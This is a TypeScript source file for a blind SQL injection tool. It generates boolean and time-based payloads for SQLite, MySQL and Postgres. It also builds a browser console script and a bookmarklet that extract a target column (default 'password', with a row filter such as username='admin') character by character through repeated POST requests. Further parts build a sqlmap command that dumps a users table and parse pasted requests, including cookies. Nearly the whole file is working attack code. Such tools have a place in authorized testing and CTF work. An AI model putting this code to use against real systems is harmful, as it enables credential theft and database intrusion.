/**
 * Blind SQL injection helpers: payload templates per DBMS and a browser snippet/bookmarklet that
 * runs ON the target page (same origin) to extract a value character by character.
 *
 * Nothing here contacts a network or targets a site. The tool only builds text the user pastes
 * into the target page's own console. See sqli-blind.ts.
 */

export type Dbms = 'sqlite' | 'mysql' | 'postgres';
export type Technique = 'boolean' | 'time';
export type Quote = 'single' | 'double' | 'none';

/** The SQL dialect bits that differ between engines. */
export interface Profile {
  /** substr(col, pos, 1). */
  substr: string;
  /** length(col). */
  length: string;
  /** function giving the numeric code of a 1-char string (unicode in SQLite, ascii elsewhere). */
  code: string;
  /** line comment that swallows the rest of the query. */
  comment: string;
  /** how to make the query hang for ~delay seconds when `cond` is true, for time-based blind. */
  sleep: (cond: string, delay: number) => string;
  /** sqlmap --dbms value. */
  sqlmap: string;
}

export const PROFILES: Record<Dbms, Profile> = {
  sqlite: {
    substr: 'substr',
    length: 'length',
    code: 'unicode',
    comment: '-- -',
    // SQLite has no SLEEP(): force a slow operation on a true condition instead.
    sleep: (cond, d) =>
      `(SELECT CASE WHEN (${cond}) THEN (WITH c(x) AS (VALUES(1) UNION ALL SELECT x+1 FROM c WHERE x<${d * 3000000}) SELECT count(*) FROM c) ELSE 0 END)`,
    sqlmap: 'sqlite',
  },
  mysql: {
    substr: 'substr',
    length: 'length',
    code: 'ascii',
    comment: '-- -',
    sleep: (cond, d) => `IF((${cond}),SLEEP(${d}),0)`,
    sqlmap: 'mysql',
  },
  postgres: {
    substr: 'substr',
    length: 'length',
    code: 'ascii',
    comment: '-- -',
    sleep: (cond, d) => `(SELECT CASE WHEN (${cond}) THEN pg_sleep(${d}) ELSE pg_sleep(0) END)`,
    sqlmap: 'postgresql',
  },
};

export const QUOTE_CHAR: Record<Quote, string> = { single: "'", double: '"', none: '' };

export interface PayloadInput {
  dbms: Dbms;
  technique: Technique;
  quote: Quote;
  /** condition selecting the target row, e.g. username='admin'. Empty = no row filter. */
  row: string;
  /** column to read, e.g. password. */
  column: string;
  delay: number;
}

export interface Payload {
  /** i18n key suffix under tool.sqli-blind.p.* describing what it does. */
  purpose: string;
  params?: Record<string, string | number>;
  payload: string;
}

export function buildPayloads(p: PayloadInput): Payload[] {
  const prof = PROFILES[p.dbms];
  const q = QUOTE_CHAR[p.quote];
  const cmt = prof.comment;
  const row = p.row.trim();
  const and = row ? `${row} AND ` : '';
  const col = p.column.trim() || 'password';
  const charAt = (pos: string) => `${prof.substr}(${col},${pos},1)`;

  const wrap = (cond: string) => `${q} OR (${cond})${cmt}`;

  const out: Payload[] = [
    { purpose: 'trueTest', payload: `${q} OR ${q || "'"}1${q || "'"}=${q || "'"}1` },
    { purpose: 'falseTest', payload: `${q} OR ${q || "'"}1${q || "'"}=${q || "'"}2` },
  ];
  if (row) out.push({ purpose: 'targetRow', payload: `${q} OR ${row}${cmt}` });

  if (p.technique === 'boolean') {
    out.push(
      { purpose: 'length', params: { col }, payload: wrap(`${and}${prof.length}(${col})=8`) },
      {
        purpose: 'charEq',
        params: {},
        payload: wrap(`${and}${charAt('1')}=${q || "'"}a${q || "'"}`),
      },
      {
        purpose: 'charCmp',
        params: { code: prof.code },
        payload: wrap(`${and}${prof.code}(${charAt('1')})>109`),
      },
    );
  } else {
    out.push(
      {
        purpose: 'timeLength',
        params: { col, delay: p.delay },
        payload: wrap(prof.sleep(`${and}${prof.length}(${col})=8`, p.delay)),
      },
      {
        purpose: 'timeChar',
        params: { code: prof.code, delay: p.delay },
        payload: wrap(prof.sleep(`${and}${prof.code}(${charAt('1')})>109`, p.delay)),
      },
    );
  }
  return out;
}

export interface SnippetInput extends PayloadInput {
  url: string;
  userField: string;
  injectField: string;
  oracle: string;
  maxLen: number;
}

/** A readable multi-line console script that extracts the value on the target page. */
export function buildSnippet(s: SnippetInput): string {
  const prof = PROFILES[s.dbms];
  const q = QUOTE_CHAR[s.quote];
  const row = s.row.trim();
  const and = row ? `${row} AND ` : '';
  const col = s.column.trim() || 'password';
  const url = s.url.trim() || 'location.href';
  const urlExpr = /^https?:/i.test(url) ? JSON.stringify(url) : url;

  const header = [
    `(async () => {`,
    `  const URL = ${urlExpr};`,
    `  const USER = ${JSON.stringify(s.userField)}, FIELD = ${JSON.stringify(s.injectField)};`,
    `  const ask = async (cond) => {`,
    `    const body = new URLSearchParams();`,
    `    body.set(USER, "x");`,
    `    body.set(FIELD, ${JSON.stringify(`${q} OR (${and}`)} + cond + ${JSON.stringify(`)${prof.comment}`)});`,
  ];

  if (s.technique === 'boolean') {
    header.push(
      `    const r = await fetch(URL, { method: "POST", body });`,
      `    return (await r.text()).includes(${JSON.stringify(s.oracle)});`,
      `  };`,
    );
  } else {
    header.push(
      `    const t0 = performance.now();`,
      `    await fetch(URL, { method: "POST", body });`,
      `    return performance.now() - t0 > ${s.delay * 1000 - 500};`,
      `  };`,
      `  const slow = (c) => ${JSON.stringify(prof.sleep('__C__', s.delay)).replace('__C__', '" + c + "')};`,
    );
  }

  const body = [
    `  let len = 0;`,
    `  for (let n = 1; n <= ${s.maxLen}; n++) {`,
    s.technique === 'boolean'
      ? `    if (await ask(${JSON.stringify(`${prof.length}(${col})=`)} + n)) { len = n; break; }`
      : `    if (await ask(slow(${JSON.stringify(`${prof.length}(${col})=`)} + n))) { len = n; break; }`,
    `  }`,
    `  console.log("length =", len);`,
    `  let out = "";`,
    `  for (let i = 1; i <= len; i++) {`,
    `    let lo = 32, hi = 126;`,
    `    while (lo < hi) {`,
    `      const m = (lo + hi) >> 1;`,
    s.technique === 'boolean'
      ? `      const c = ${JSON.stringify(`${prof.code}(${prof.substr}(${col},`)} + i + ${JSON.stringify(',1))>')} + m;`
      : `      const c = slow(${JSON.stringify(`${prof.code}(${prof.substr}(${col},`)} + i + ${JSON.stringify(',1))>')} + m);`,
    `      if (await ask(c)) lo = m + 1; else hi = m;`,
    `    }`,
    `    out += String.fromCharCode(lo);`,
    `    console.log(i, out);`,
    `  }`,
    `  console.log("RESULT =", out);`,
    `  return out;`,
    `})();`,
  ];

  return [...header, ...body].join('\n');
}

/** Single-line javascript: bookmarklet from the snippet (same code, URL-encoded). */
export function buildBookmarklet(snippet: string): string {
  const oneLine = snippet
    .split('\n')
    .map((l) => l.trim())
    .join(' ');
  return 'javascript:' + encodeURIComponent(oneLine);
}

export function sqlmapCommand(s: SnippetInput): string {
  const prof = PROFILES[s.dbms];
  const tech = s.technique === 'boolean' ? 'B' : 'T';
  const data = `${s.userField}=admin&${s.injectField}=x`;
  const parts = [
    `sqlmap -u ${JSON.stringify(s.url.trim() || 'http://TARGET/')}`,
    `--data=${JSON.stringify(data)}`,
    `-p ${s.injectField}`,
    `--dbms=${prof.sqlmap}`,
    `--technique=${tech}`,
  ];
  if (s.technique === 'boolean' && s.oracle.trim())
    parts.push(`--string=${JSON.stringify(s.oracle.trim())}`);
  parts.push('--dump -T users --batch');
  return parts.join(' ');
}

export interface ParsedRequest {
  url?: string;
  fields: string[];
  cookie?: string;
}

/** Best-effort read of a pasted URL, "Copy as cURL" line, or raw request for URL + POST fields. */
export function parseRequest(input: string): ParsedRequest {
  const out: ParsedRequest = { fields: [] };
  const text = input.trim();
  if (!text) return out;

  const url = text.match(/https?:\/\/[^\s'"]+/i);
  if (url) out.url = url[0];

  const data = text.match(/(?:--data(?:-raw|-urlencode)?|-d)\s+(['"])([\s\S]*?)\1/i);
  if (data?.[2]) {
    for (const pair of data[2].split('&')) {
      const key = pair.split('=')[0]?.trim();
      if (key) out.fields.push(key);
    }
  }

  const cookie =
    text.match(/(?:-b|--cookie)\s+(['"])([\s\S]*?)\1/i) ??
    text.match(/-H\s+(['"])\s*cookie:\s*([\s\S]*?)\1/i);
  if (cookie?.[2]) out.cookie = cookie[2].trim();

  return out;
}
